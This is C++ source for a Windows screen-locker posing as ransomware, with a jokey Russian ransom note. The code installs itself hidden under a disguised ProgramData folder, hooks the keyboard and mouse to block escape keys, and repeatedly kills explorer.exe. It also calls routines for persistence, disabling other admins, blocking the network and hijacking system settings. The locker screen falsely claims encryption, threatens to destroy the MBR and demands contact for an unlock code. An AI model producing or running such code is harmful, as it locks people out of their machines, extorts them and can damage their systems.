// SELF INSTALL
// ============================================================
static void InstallSelf()
{
    wchar_t src[MAX_PATH]; GetModuleFileNameW(nullptr, src, MAX_PATH);
    std::wstring s = src;
    if (_wcsicmp(s.c_str(), g_ExePath.c_str()) == 0) return;
    EnsureDir(g_InstallDir);
    if (GetFileAttributesW(g_ExePath.c_str()) == INVALID_FILE_ATTRIBUTES)
    {
        CopyFileW(src, g_ExePath.c_str(), FALSE);
        SetFileAttributesW(g_ExePath.c_str(), FILE_ATTRIBUTE_HIDDEN);
        std::wstring orig = g_ExePath + L".orig";
        CopyFileW(g_ExePath.c_str(), orig.c_str(), FALSE);
        SetFileAttributesW(orig.c_str(), FILE_ATTRIBUTE_HIDDEN);
    }
}

// ============================================================
// GLOBALS / HOOKS / UI
// ============================================================
static HHOOK g_hKeyHook = nullptr;
static HHOOK g_hMouseHook = nullptr;
static HWND  g_hLocker = nullptr;
static HWND  g_hEdit = nullptr;
static HWND  g_hWarning = nullptr;
static HBRUSH g_hBlack = nullptr;
static HBRUSH g_hBlue = nullptr;
static HBRUSH g_hDarkRed = nullptr;
static HBRUSH g_hWhite = nullptr;
static HFONT g_hConsolasBig = nullptr;
static HFONT g_hConsolasMid = nullptr;
static HFONT g_hConsolasSmall = nullptr;
static HFONT g_hConsolasHuge = nullptr;
static std::wstring g_LoadingScript;
static IPicture* g_pSkull = nullptr;

static const int TIMER_PROGRESS = 2;
static const int TIMER_WARN_CLOSE = 4;
static const int TIMER_RED_FRAME = 5;
static const int TIMER_HEAL = 6;
static const int TIMER_ART_CLOSE = 7;
static const int TIMER_PW_ERROR_CLEAR = 8;

static void ShowWarningInternal();

static LRESULT CALLBACK LowLevelKeyboard(int nCode, WPARAM wParam, LPARAM lParam)
{
    if (nCode == HC_ACTION && !g_Recovering)
    {
        KBDLLHOOKSTRUCT* k = (KBDLLHOOKSTRUCT*)lParam;
        if (wParam == WM_KEYDOWN || wParam == WM_SYSKEYDOWN)
        {
            bool ctrl = (GetAsyncKeyState(VK_CONTROL) & 0x8000) != 0;
            bool alt = (GetAsyncKeyState(VK_MENU) & 0x8000) != 0;
            bool shift = (GetAsyncKeyState(VK_SHIFT) & 0x8000) != 0;
            DWORD vk = k->vkCode;
            bool block =
                (alt && vk == VK_F4) || (alt && vk == VK_TAB) || (alt && vk == VK_ESCAPE) ||
                (alt && vk == VK_SPACE) || (ctrl && vk == VK_ESCAPE) ||
                (ctrl && shift && vk == VK_ESCAPE) ||
                (vk == VK_LWIN) || (vk == VK_RWIN) || (vk == VK_SNAPSHOT);
            if (block)
            {
                ShowWarningInternal();
                return 1;
            }
        }
    }
    return CallNextHookEx(g_hKeyHook, nCode, wParam, lParam);
}

static LRESULT CALLBACK LowLevelMouse(int nCode, WPARAM wParam, LPARAM lParam)
{
    if (nCode == HC_ACTION && !g_Recovering)
    {
        if (wParam == WM_RBUTTONDOWN || wParam == WM_RBUTTONUP)
            return 1;
    }
    return CallNextHookEx(g_hMouseHook, nCode, wParam, lParam);
}

static void InstallHooks()
{
    if (!g_hKeyHook)
        g_hKeyHook = SetWindowsHookExW(WH_KEYBOARD_LL, LowLevelKeyboard, GetModuleHandleW(nullptr), 0);
    if (!g_hMouseHook)
        g_hMouseHook = SetWindowsHookExW(WH_MOUSE_LL, LowLevelMouse, GetModuleHandleW(nullptr), 0);
}

static void RemoveHooks()
{
    if (g_hKeyHook) { UnhookWindowsHookEx(g_hKeyHook); g_hKeyHook = nullptr; }
    if (g_hMouseHook) { UnhookWindowsHookEx(g_hMouseHook); g_hMouseHook = nullptr; }
}

static LRESULT CALLBACK WarningProc(HWND hWnd, UINT msg, WPARAM wParam, LPARAM lParam)
{
    switch (msg)
    {
    case WM_PAINT:
    {
        PAINTSTRUCT ps;
        HDC hdc = BeginPaint(hWnd, &ps);
        RECT rc; GetClientRect(hWnd, &rc);
        FillRect(hdc, &rc, g_hDarkRed);
        SetBkMode(hdc, TRANSPARENT);
        SetTextColor(hdc, RGB(255, 255, 255));
        SelectObject(hdc, g_hConsolasMid);
        DrawTextW(hdc, L"ОБНАРУЖЕНА ПОПЫТКА ОБХОДА СИСТЕМЫ!", -1, &rc, DT_CENTER | DT_VCENTER | DT_WORDBREAK);
        EndPaint(hWnd, &ps);
        return 0;
    }
    case WM_KEYDOWN:
    case WM_LBUTTONDOWN:
        KillTimer(hWnd, TIMER_WARN_CLOSE);
        DestroyWindow(hWnd);
        return 0;
    case WM_TIMER:
        if (wParam == TIMER_WARN_CLOSE)
        {
            KillTimer(hWnd, TIMER_WARN_CLOSE);
            DestroyWindow(hWnd);
        }
        return 0;
    case WM_DESTROY:
        g_hWarning = nullptr;
        return 0;
    }
    return DefWindowProcW(hWnd, msg, wParam, lParam);
}

static void ShowWarningInternal()
{
    if (g_hWarning && IsWindow(g_hWarning)) return;
    int sw = GetSystemMetrics(SM_CXSCREEN);
    int sh = GetSystemMetrics(SM_CYSCREEN);
    int w = 280, h = 130;
    HWND hwnd = CreateWindowExW(WS_EX_TOPMOST | WS_EX_TOOLWINDOW, L"VantaWarn", L"", WS_POPUP | WS_VISIBLE,
        (sw - w) / 2, (sh - h) / 2, w, h, nullptr, nullptr, GetModuleHandleW(nullptr), nullptr);
    if (!hwnd) return;
    g_hWarning = hwnd;
    SetWindowPos(hwnd, HWND_TOPMOST, 0, 0, 0, 0, SWP_NOMOVE | SWP_NOSIZE);
    SetTimer(hwnd, TIMER_WARN_CLOSE, 3000, nullptr);
    SetForegroundWindow(hwnd);
}

static void LoadSkullFromResource()
{
    HRSRC hRes = FindResourceW(nullptr, MAKEINTRESOURCEW(IDR_SKULL), RT_RCDATA);
    if (!hRes) return;
    DWORD size = SizeofResource(nullptr, hRes);
    HGLOBAL hMem = LoadResource(nullptr, hRes);
    if (!hMem) return;
    LPVOID pData = LockResource(hMem);
    if (!pData) return;

    IStream* pStream = SHCreateMemStream((const BYTE*)pData, size);
    if (!pStream) return;
    OleLoadPicture(pStream, size, FALSE, IID_IPicture, (LPVOID*)&g_pSkull);
    pStream->Release();
}

static void DrawSkullFromResource(HDC hdc, int cx, int cy)
{
    if (!g_pSkull) return;
    long picW = 0, picH = 0;
    g_pSkull->get_Width(&picW);
    g_pSkull->get_Height(&picH);

    int targetW = 200, targetH = 200;
    HDC memDC = CreateCompatibleDC(hdc);
    HBITMAP memBmp = CreateCompatibleBitmap(hdc, targetW, targetH);
    HGDIOBJ oldBmp = SelectObject(memDC, memBmp);
    PatBlt(memDC, 0, 0, targetW, targetH, BLACKNESS);
    HRGN hRgn = CreateRectRgn(0, 0, targetW, targetH);
    SelectClipRgn(memDC, hRgn);
    g_pSkull->Render(memDC, 0, 0, targetW, targetH, 0, picH, picW, -picH, nullptr);
    SelectClipRgn(memDC, nullptr);
    DeleteObject(hRgn);
    BitBlt(hdc, cx - targetW / 2, cy - targetH / 2, targetW, targetH, memDC, 0, 0, SRCCOPY);
    SelectObject(memDC, oldBmp);
    DeleteObject(memBmp);
    DeleteDC(memDC);
}

static LRESULT CALLBACK LoadingProc(HWND hWnd, UINT msg, WPARAM wParam, LPARAM lParam)
{
    switch (msg)
    {
    case WM_CREATE:
        SetTimer(hWnd, TIMER_PROGRESS, 30, nullptr);
        return 0;
    case WM_PAINT:
    {
        PAINTSTRUCT ps;
        HDC hdc = BeginPaint(hWnd, &ps);
        RECT rc; GetClientRect(hWnd, &rc);
        FillRect(hdc, &rc, g_hBlack);
        SetBkMode(hdc, TRANSPARENT);
        int w = rc.right, h = rc.bottom;
        SetTextColor(hdc, RGB(255, 40, 40));
        SelectObject(hdc, g_hConsolasMid);
        RECT tr = rc; tr.left = 40; tr.top = 30; tr.right = w - 40;
        DrawTextW(hdc, g_LoadingScript.c_str(), -1, &tr, DT_LEFT | DT_TOP | DT_NOCLIP);
        DrawSkullFromResource(hdc, w / 2, h / 2 + 80);
        EndPaint(hWnd, &ps);
        return 0;
    }
    case WM_TIMER:
        if (wParam == TIMER_PROGRESS)
        {
            static int tick = 0;
            tick++;
            if (tick >= 133)
            {
                KillTimer(hWnd, TIMER_PROGRESS);
                DestroyWindow(hWnd);
            }
        }
        return 0;
    case WM_DESTROY:
        KillTimer(hWnd, TIMER_PROGRESS);
        return 0;
    }
    return DefWindowProcW(hWnd, msg, wParam, lParam);
}

static void RunLoading(HWND* outHwnd)
{
    g_LoadingScript =
        L"Booting Windows .....\r\n"
        L"Boot error: 0x03527737\r\n"
        L"Boot error: 0x0266712\r\n"
        L"Boot error: 0x02897593\r\n"
        L"Boot error: 0x01447812\r\n"
        L"Boot error: 0x0150974\r\n"
        L"Boot error: 0x03873700\r\n"
        L"Boot error: 0x0700882\r\n"
        L"Boot error: 0x03803618\r\n"
        L"Memory section at address 0x0424* is locked!\r\n"
        L"Service BurmaldaCryptor started.\r\n\r\n"
        L"* Windows locked!\r\n";

    int sw = GetSystemMetrics(SM_CXSCREEN);
    int sh = GetSystemMetrics(SM_CYSCREEN);
    HWND hwnd = CreateWindowExW(WS_EX_TOPMOST | WS_EX_TOOLWINDOW, L"VantaLoad", L"", WS_POPUP | WS_VISIBLE,
        0, 0, sw, sh, nullptr, nullptr, GetModuleHandleW(nullptr), nullptr);
    *outHwnd = hwnd;
    if (hwnd)
    {
        ShowWindow(hwnd, SW_MAXIMIZE);
        SetForegroundWindow(hwnd);
    }
}

// ============================================================
// ART WINDOW
// ============================================================
static const wchar_t* g_AsciiArt =
    L"⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢤⣶⣄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\r\n"
    L"⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣀⣤⡾⠿⢿⡀⠀⠀⠀⠀⣠⣶⣿⣷⠀⠀⠀⠀\r\n"
    L"⠀⠀⠀⠀⠀⠀⠀⠀⢀⣴⣦⣴⣿⡋⠀⠀⠈⢳⡄⠀⢠⣾⣿⠁⠈⣿⡆⠀⠀⠀\r\n"
    L"⠀⠀⠀⠀⠀⠀⠀⣰⣿⣿⠿⠛⠉⠉⠁⠀⠀⠀⠹⡄⣿⣿⣿⠀⠀⢹⡇⠀⠀⠀\r\n"
    L"⠀⠀⠀⠀⠀⣠⣾⡿⠋⠁⠀⠀⠀⠀⠀⠀⠀⠀⣰⣏⢻⣿⣿⡆⠀⠸⣿⠀⠀⠀\r\n"
    L"⠀⠀⠀⢀⣴⠟⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣾⣿⣿⣆⠹⣿⣷⠀⢘⣿⠀⠀⠀\r\n"
    L"⠀⠀⢀⡾⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢰⣿⣿⠋⠉⠛⠂⠹⠿⣲⣿⣿⣧⠀⠀\r\n"
    L"⠀⢠⠏⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢀⣤⣿⣿⣿⣷⣾⣿⡇⢀⠀⣼⣿⣿⣿⣧⠀\r\n"
    L"⠰⠃⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢠⣾⣿⣿⣿⣿⣿⣿⣿⣿⣿⠀⡘⢿⣿⣿⣿⠀\r\n"
    L"⠁⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠸⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⠀⣷⡈⠿⢿⣿⡆\r\n"
    L"⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠙⠛⠁⢙⠛⣿⣿⣿⣿⡟⠀⡿⠀⠀⢀⣿⡇\r\n"
    L"⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠘⣶⣤⣉⣛⠻⠇⢠⣿⣾⣿⡄⢻⡇\r\n"
    L"⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⣿⣿⣿⣿⣦⣤⣾⣿⣿⣿⣿⣆⠁\r\n"
    L"⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀\r\n";

static LRESULT CALLBACK ArtProc(HWND hWnd, UINT msg, WPARAM wParam, LPARAM lParam)
{
    switch (msg)
    {
    case WM_CREATE:
        SetTimer(hWnd, TIMER_ART_CLOSE, 2000, nullptr);
        return 0;
    case WM_PAINT:
    {
        PAINTSTRUCT ps;
        HDC hdc = BeginPaint(hWnd, &ps);
        RECT rc; GetClientRect(hWnd, &rc);
        HBRUSH redBrush = CreateSolidBrush(RGB(180, 0, 0));
        FillRect(hdc, &rc, redBrush);
        DeleteObject(redBrush);
        SetBkMode(hdc, TRANSPARENT);
        SetTextColor(hdc, RGB(255, 255, 255));
        SelectObject(hdc, g_hConsolasBig);
        RECT ar = rc; ar.left = 20; ar.top = 20;
        DrawTextW(hdc, g_AsciiArt, -1, &ar, DT_LEFT | DT_TOP | DT_NOCLIP);
        EndPaint(hWnd, &ps);
        return 0;
    }
    case WM_TIMER:
        if (wParam == TIMER_ART_CLOSE)
        {
            KillTimer(hWnd, TIMER_ART_CLOSE);
            DestroyWindow(hWnd);
        }
        return 0;
    case WM_DESTROY:
        KillTimer(hWnd, TIMER_ART_CLOSE);
        return 0;
    }
    return DefWindowProcW(hWnd, msg, wParam, lParam);
}

static void RunArt(HWND* outHwnd)
{
    int sw = GetSystemMetrics(SM_CXSCREEN);
    int sh = GetSystemMetrics(SM_CYSCREEN);
    HWND hwnd = CreateWindowExW(WS_EX_TOPMOST | WS_EX_TOOLWINDOW, L"VantaArt", L"", WS_POPUP | WS_VISIBLE,
        0, 0, sw, sh, nullptr, nullptr, GetModuleHandleW(nullptr), nullptr);
    *outHwnd = hwnd;
    if (hwnd)
    {
        ShowWindow(hwnd, SW_MAXIMIZE);
        SetForegroundWindow(hwnd);
    }
}

// ============================================================
// LOCKER WINDOW
// ============================================================
static void DoRecovery();
static LRESULT CALLBACK EditSubclassProc(HWND hWnd, UINT msg, WPARAM wParam, LPARAM lParam, UINT_PTR uIdSubclass, DWORD_PTR dwRefData);

static void CheckPassword(HWND hWnd)
{
    wchar_t buf[256]; GetWindowTextW(g_hEdit, buf, 256);
    if (wcscmp(buf, UNLOCK_PASSWORD) == 0)
    {
        g_Recovering = true;
        // Kill heal timer FIRST so it can't re-lock during recovery
        KillTimer(hWnd, TIMER_HEAL);
        RemoveHooks();
        DoRecovery();
        DestroyWindow(hWnd);
    }
    else
    {
        g_PasswordError = true;
        SetWindowTextW(g_hEdit, L"Неверный пароль!");
        g_Attempts++;
        InvalidateRect(hWnd, nullptr, FALSE);
        SetTimer(hWnd, TIMER_PW_ERROR_CLEAR, 2000, nullptr);
        SetTimer(hWnd, TIMER_RED_FRAME, 500, nullptr);
    }
}

static void LayoutLocker(HWND hWnd)
{
    if (!g_hEdit) return;
    RECT rc; GetClientRect(hWnd, &rc);
    int cw = rc.right - rc.left;
    int ch = rc.bottom - rc.top;
    int editW = 600;
    int editH = 32;
    int ex = (cw - editW) / 2;
    int ey = ch / 2 + 115;
    MoveWindow(g_hEdit, ex, ey, editW, editH, TRUE);
}

static void DrawLockerLayout(HDC hdc, HWND hWnd)
{
    RECT rc; GetClientRect(hWnd, &rc);
    FillRect(hdc, &rc, g_hBlue);
    SetBkMode(hdc, TRANSPARENT);
    int cw = rc.right, ch = rc.bottom;
    int boxW = 900;
    int boxX = (cw - boxW) / 2;
    int boxY = ch / 2 - 160;

    RECT titleBox = { boxX + 200, boxY, boxX + boxW - 200, boxY + 40 };
    FillRect(hdc, &titleBox, g_hWhite);
    SetTextColor(hdc, RGB(0, 0, 0));
    SelectObject(hdc, g_hConsolasSmall);
    DrawTextW(hdc, L"Ваши файлы зашифрованы", -1, &titleBox, DT_CENTER | DT_VCENTER | DT_SINGLELINE);

    RECT descBox = { boxX, boxY + 50, boxX + boxW, boxY + 310 };
    HPEN pen = CreatePen(PS_SOLID, 2, RGB(255, 255, 255));
    HGDIOBJ oldPen = SelectObject(hdc, pen);
    HGDIOBJ oldBrush = SelectObject(hdc, GetStockObject(NULL_BRUSH));
    Rectangle(hdc, descBox.left, descBox.top, descBox.right, descBox.bottom);
    SelectObject(hdc, oldPen); SelectObject(hdc, oldBrush);
    DeleteObject(pen);

    SelectObject(hdc, g_hConsolasSmall);
    SetTextColor(hdc, RGB(255, 255, 255));
    RECT descText = { descBox.left + 15, descBox.top + 15, descBox.right - 15, descBox.bottom - 15 };
    DrawTextW(hdc,
        L"Ой ой ой! Вы подверглись масштабной хакерской атаке и теперь ваш компьютер\r\n"
        L"заблокирован, а все файлы на нём зашифрованы хакерской группировкой\r\n"
        L"BURMALDAKERS. Любые действия, связанные с попыткой обмануть систему нанесут\r\n"
        L"непоправимый вред Вашему компьютеру и приведут к потере важной\r\n"
        L"информации без возможности восстановления. При попытке снять блокировку\r\n"
        L"MBR (главный загрузчик материнской платы) будет снесён, диск отформатирован а все компоненты\r\n"
        L"компьютера будут украдены мамой птицей в качестве поддержки нашей группировки. (Если че, данный BurmaldaLocker не является UXcryptor, просто похожий стиль, но коды разные;) )\r\n\r\n"
        L"                Для разблокировки свяжитесь с   @PAPA_VINOGRAD",
        -1, &descText, DT_LEFT | DT_TOP | DT_WORDBREAK);

    SelectObject(hdc, g_hConsolasSmall);
    SetTextColor(hdc, RGB(255, 255, 255));
    RECT label = { boxX + 15, boxY + 320, boxX + boxW - 15, boxY + 350 };
    DrawTextW(hdc, L"Введите код разблокировки:", -1, &label, DT_CENTER | DT_VCENTER | DT_SINGLELINE);

    RECT enterBox = { boxX + boxW - 150, boxY + 320, boxX + boxW - 15, boxY + 350 };
    SelectObject(hdc, g_hConsolasSmall);
    SetTextColor(hdc, RGB(255, 255, 255));
    DrawTextW(hdc, L"Enter [Ввод]", -1, &enterBox, DT_RIGHT | DT_VCENTER | DT_SINGLELINE);

    wchar_t comp[256]; DWORD csz = 256;
    GetComputerNameW(comp, &csz);
    wchar_t pcLine[512];
    swprintf(pcLine, 512, L"Current PC: %s", comp);
    RECT pcBox = { boxX, boxY + 320, boxX + 400, boxY + 350 };
    DrawTextW(hdc, pcLine, -1, &pcBox, DT_LEFT | DT_VCENTER | DT_SINGLELINE);

    wchar_t idLine[256];
    swprintf(idLine, 256, L"ID: %s", g_PcId.c_str());
    RECT idBox = { 30, ch - 40, cw - 30, ch - 10 };
    SetTextColor(hdc, RGB(200, 200, 200));
    DrawTextW(hdc, idLine, -1, &idBox, DT_LEFT | DT_BOTTOM | DT_SINGLELINE);
}

static LRESULT CALLBACK LockerProc(HWND hWnd, UINT msg, WPARAM wParam, LPARAM lParam)
{
    switch (msg)
    {
    case WM_CREATE:
        g_hLocker = hWnd;
        SetTimer(hWnd, TIMER_HEAL, 4000, nullptr);
        return 0;
    case WM_SIZE:
        LayoutLocker(hWnd);
        InvalidateRect(hWnd, nullptr, FALSE);
        return 0;
    case WM_PAINT:
    {
        PAINTSTRUCT ps;
        HDC hdc = BeginPaint(hWnd, &ps);
        DrawLockerLayout(hdc, hWnd);
        EndPaint(hWnd, &ps);
        return 0;
    }
    case WM_CTLCOLOREDIT:
    {
        HDC hdc = (HDC)wParam;
        if (g_PasswordError)
        {
            SetTextColor(hdc, RGB(255, 0, 0));
            SetBkColor(hdc, RGB(255, 255, 255));
        }
        else
        {
            SetTextColor(hdc, RGB(0, 0, 0));
            SetBkColor(hdc, RGB(255, 255, 255));
        }
        return (LRESULT)g_hWhite;
    }
    case WM_TIMER:
        if (wParam == TIMER_RED_FRAME)
        {
            KillTimer(hWnd, TIMER_RED_FRAME);
            InvalidateRect(hWnd, nullptr, FALSE);
        }
        else if (wParam == TIMER_PW_ERROR_CLEAR)
        {
            KillTimer(hWnd, TIMER_PW_ERROR_CLEAR);
            SetWindowTextW(g_hEdit, L"");
            g_PasswordError = false;
            InvalidateRect(hWnd, nullptr, FALSE);
            SetFocus(g_hEdit);
        }
        else if (wParam == TIMER_HEAL)
        {
            // Skip if recovering — recovery already killed timer but guard anyway
            if (g_Recovering)
            {
                KillTimer(hWnd, TIMER_HEAL);
                return 0;
            }
            EnsurePersistence();
            // Re-kill explorer only if desktop came back while locked
            KillProcessesByName(L"explorer.exe");
            if (GetForegroundWindow() != hWnd)
            {
                SetForegroundWindow(hWnd);
                SetWindowPos(hWnd, HWND_TOPMOST, 0, 0, 0, 0, SWP_NOMOVE | SWP_NOSIZE);
            }
        }
        return 0;
    case WM_CLOSE:
        if (!g_Recovering) return 0;
        break;
    case WM_DESTROY:
        PostQuitMessage(0);
        return 0;
    }
    return DefWindowProcW(hWnd, msg, wParam, lParam);
}

static void RunLocker()
{
    int sw = GetSystemMetrics(SM_CXSCREEN);
    int sh = GetSystemMetrics(SM_CYSCREEN);
    HWND hwnd = CreateWindowExW(WS_EX_TOPMOST | WS_EX_TOOLWINDOW, L"VantaLocker", L"", WS_POPUP | WS_VISIBLE,
        0, 0, sw, sh, nullptr, nullptr, GetModuleHandleW(nullptr), nullptr);
    if (!hwnd) return;

    g_hLocker = hwnd;
    ShowWindow(hwnd, SW_MAXIMIZE);
    SetForegroundWindow(hwnd);

    g_hEdit = CreateWindowExW(0, L"EDIT", L"",
        WS_CHILD | WS_VISIBLE | ES_CENTER | ES_AUTOHSCROLL,
        0, 0, 600, 32, hwnd, (HMENU)1001, GetModuleHandleW(nullptr), nullptr);
    SendMessageW(g_hEdit, WM_SETFONT, (WPARAM)g_hConsolasMid, TRUE);
    SendMessageW(g_hEdit, EM_SETLIMITTEXT, 256, 0);

    LayoutLocker(hwnd);
    SetWindowSubclass(g_hEdit, EditSubclassProc, 1, 0);
    SetFocus(g_hEdit);
    InvalidateRect(hwnd, nullptr, TRUE);
}

static LRESULT CALLBACK EditSubclassProc(HWND hWnd, UINT msg, WPARAM wParam, LPARAM lParam, UINT_PTR uIdSubclass, DWORD_PTR dwRefData)
{
    if (msg == WM_KEYDOWN && wParam == VK_RETURN)
    {
        CheckPassword(g_hLocker);
        return 0;
    }
    if (msg == WM_PASTE || msg == WM_COPY || msg == WM_CUT)
        return 0;
    if (msg == WM_CHAR || msg == WM_KEYUP)
    {
        LRESULT r = DefSubclassProc(hWnd, msg, wParam, lParam);
        if (g_hLocker) InvalidateRect(g_hLocker, nullptr, FALSE);
        return r;
    }
    return DefSubclassProc(hWnd, msg, wParam, lParam);
}

// ============================================================
// RECOVERY — proper order, no post-unlock kill, explorer spawned once
// ============================================================
static void DoRecovery()
{
    // 1. Restore winlogon values FIRST (Shell/Userinit/StubPath) so next explorer start
    //    runs under normal shell, not our exe.
    RestoreWinlogon();

    // 2. Remove all persistence BEFORE anything else can re-fire it
    ScStopAndDelete();

    wchar_t cmd[1024];
    swprintf(cmd, 1024, L"schtasks /delete /tn \"%s\" /f", TASK_ONLOGON);
    RunHidden(cmd);
    swprintf(cmd, 1024, L"schtasks /delete /tn \"%s\" /f", TASK_ONSTART);
    RunHidden(cmd);

    // 3. Restore policy / IFEO / ACL / hardening / network
    RestorePolicies();
    RestoreIfeo();
    RestoreAcl();
    RestoreNetworkBlock();
    RestoreHardening();

    // 4. Clean up Run key entry
    RegDeleteValueSafe(HKEY_LOCAL_MACHINE,
        L"SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run", SVC_NAME);

    // 5. Remove our install dir & exe (via batch, after we exit)
    if (!g_InstallDir.empty())
    {
        std::wstring exeCopy = g_ExePath;
        wchar_t tmp[MAX_PATH];
        GetTempPathW(MAX_PATH, tmp);
        std::wstring bat = std::wstring(tmp) + L"vanta_cleanup.bat";
        HANDLE h = CreateFileW(bat.c_str(), GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, nullptr);
        if (h != INVALID_HANDLE_VALUE)
        {
            wchar_t body[1024];
            swprintf(body, 1024,
                L"@echo off\r\n"
                L"ping 127.0.0.1 -n 3 >nul\r\n"
                L"del /f /q \"%ls\" 2>nul\r\n"
                L"del /f /q \"%ls.orig\" 2>nul\r\n"
                L"rmdir /s /q \"%ls\" 2>nul\r\n"
                L"del /f /q \"%%~f0\" 2>nul\r\n",
                exeCopy.c_str(), exeCopy.c_str(), g_InstallDir.c_str());
            DWORD wr = 0;
            WriteFile(h, body, (DWORD)(wcslen(body) * sizeof(wchar_t)), &wr, nullptr);
            CloseHandle(h);
            RunHidden(bat);
        }
    }

    RegDeleteKeyTreeSafe(HKEY_LOCAL_MACHINE, REG_ROOT);

    // 6. Kill any leftover explorer instance from BEFORE restore (user may have started one),
    //    then start a fresh one — only once — and give it time to come up.
    KillProcessesByName(L"explorer.exe");
    Sleep(800);

    {
        STARTUPINFOW si = { sizeof(si) };
        PROCESS_INFORMATION pi = {};
        std::wstring cmdLine = L"C:\\Windows\\explorer.exe";
        if (CreateProcessW(nullptr, cmdLine.data(), nullptr, nullptr, FALSE,
            0, nullptr, L"C:\\Windows", &si, &pi))
        {
            CloseHandle(pi.hProcess);
            CloseHandle(pi.hThread);
        }
    }

    // Give shell a moment, fall back to userinit if needed
    Sleep(1500);
    if (GetShellWindow() == nullptr)
    {
        STARTUPINFOW si2 = { sizeof(si2) };
        PROCESS_INFORMATION pi2 = {};
        std::wstring cmd2 = L"C:\\Windows\\system32\\userinit.exe";
        CreateProcessW(nullptr, cmd2.data(), nullptr, nullptr, FALSE,
            0, nullptr, L"C:\\Windows\\system32", &si2, &pi2);
        if (pi2.hProcess) { CloseHandle(pi2.hProcess); CloseHandle(pi2.hThread); }
    }
}

static void InitPaths()
{
    wchar_t exe[MAX_PATH]; GetModuleFileNameW(nullptr, exe, MAX_PATH);
    std::wstring currentExe = exe;
    if (currentExe.find(L"\\ProgramData\\Microsoft\\") != std::wstring::npos)
    {
        std::wstring dir = currentExe;
        size_t pos = dir.find_last_of(L'\\');
        if (pos != std::wstring::npos) dir = dir.substr(0, pos);
        g_InstallDir = dir;
        g_ExePath = currentExe;
    }
    else
    {
        g_InstallDir = GetProgramDataDir() + L"\\Microsoft\\" + RandomName();
        g_ExePath = g_InstallDir + L"\\svc.exe";
    }
    g_PcId = MakePcId();
}

static void RegisterClasses()
{
    WNDCLASSEXW wc = { sizeof(wc) };
    wc.lpfnWndProc = LoadingProc;
    wc.hInstance = GetModuleHandleW(nullptr);
    wc.hCursor = LoadCursorW(nullptr, IDC_ARROW);
    wc.hbrBackground = g_hBlack;
    wc.lpszClassName = L"VantaLoad";
    RegisterClassExW(&wc);

    wc.lpfnWndProc = ArtProc;
    wc.hbrBackground = g_hDarkRed;
    wc.lpszClassName = L"VantaArt";
    RegisterClassExW(&wc);

    wc.lpfnWndProc = LockerProc;
    wc.hbrBackground = g_hBlue;
    wc.lpszClassName = L"VantaLocker";
    RegisterClassExW(&wc);

    wc.lpfnWndProc = WarningProc;
    wc.hbrBackground = g_hDarkRed;
    wc.lpszClassName = L"VantaWarn";
    RegisterClassExW(&wc);
}

static void CreateFonts()
{
    g_hConsolasBig = CreateFontW(-32, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, FIXED_PITCH, L"Consolas");
    g_hConsolasMid = CreateFontW(-22, 0, 0, 0, FW_NORMAL, FALSE, FALSE, FALSE, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, FIXED_PITCH, L"Consolas");
    g_hConsolasSmall = CreateFontW(-18, 0, 0, 0, FW_NORMAL, FALSE, FALSE, FALSE, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, FIXED_PITCH, L"Consolas");
    g_hConsolasHuge = CreateFontW(-48, 0, 0, 0, FW_BOLD, FALSE, FALSE, FALSE, DEFAULT_CHARSET, OUT_DEFAULT_PRECIS, CLIP_DEFAULT_PRECIS, CLEARTYPE_QUALITY, FIXED_PITCH, L"Consolas");
}

int WINAPI wWinMain(HINSTANCE hInstance, HINSTANCE, PWSTR cmdline, int)
{
    srand((unsigned)GetTickCount64());
    g_hBlack = CreateSolidBrush(RGB(0, 0, 0));
    g_hBlue = CreateSolidBrush(RGB(0, 20, 110));
    g_hDarkRed = CreateSolidBrush(RGB(120, 0, 0));
    g_hWhite = CreateSolidBrush(RGB(255, 255, 255));

    bool bgMode = cmdline && wcsstr(cmdline, L"--bg") != nullptr;

    InitPaths();
    EnsureDir(g_InstallDir);
    InstallSelf();

    if (!bgMode)
    {
        InstallPersistence();
        DisableOtherAdmins();
        ApplyNetworkBlock();
        ApplyHardening();
        ApplyPolicies();
        ApplyAcl();
        ApplyIfeo();
    }

    LoadSkullFromResource();
    CreateFonts();
    RegisterClasses();
    InstallHooks();

    KillProcessesByName(L"explorer.exe");
    RunHidden(L"taskkill /F /IM explorer.exe");

    HWND hLoading = nullptr;
    RunLoading(&hLoading);

    MSG msg;
    while (hLoading && IsWindow(hLoading))
    {
        if (PeekMessageW(&msg, nullptr, 0, 0, PM_REMOVE))
        {
            TranslateMessage(&msg);
            DispatchMessageW(&msg);
        }
        Sleep(10);
    }

    HWND hArt = nullptr;
    RunArt(&hArt);
    while (hArt && IsWindow(hArt))
    {
        if (PeekMessageW(&msg, nullptr, 0, 0, PM_REMOVE))
        {
            TranslateMessage(&msg);
            DispatchMessageW(&msg);
        }
        Sleep(10);
    }

    RunLocker();

    while (GetMessageW(&msg, nullptr, 0, 0))
    {
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }

    RemoveHooks();
    return 0;
}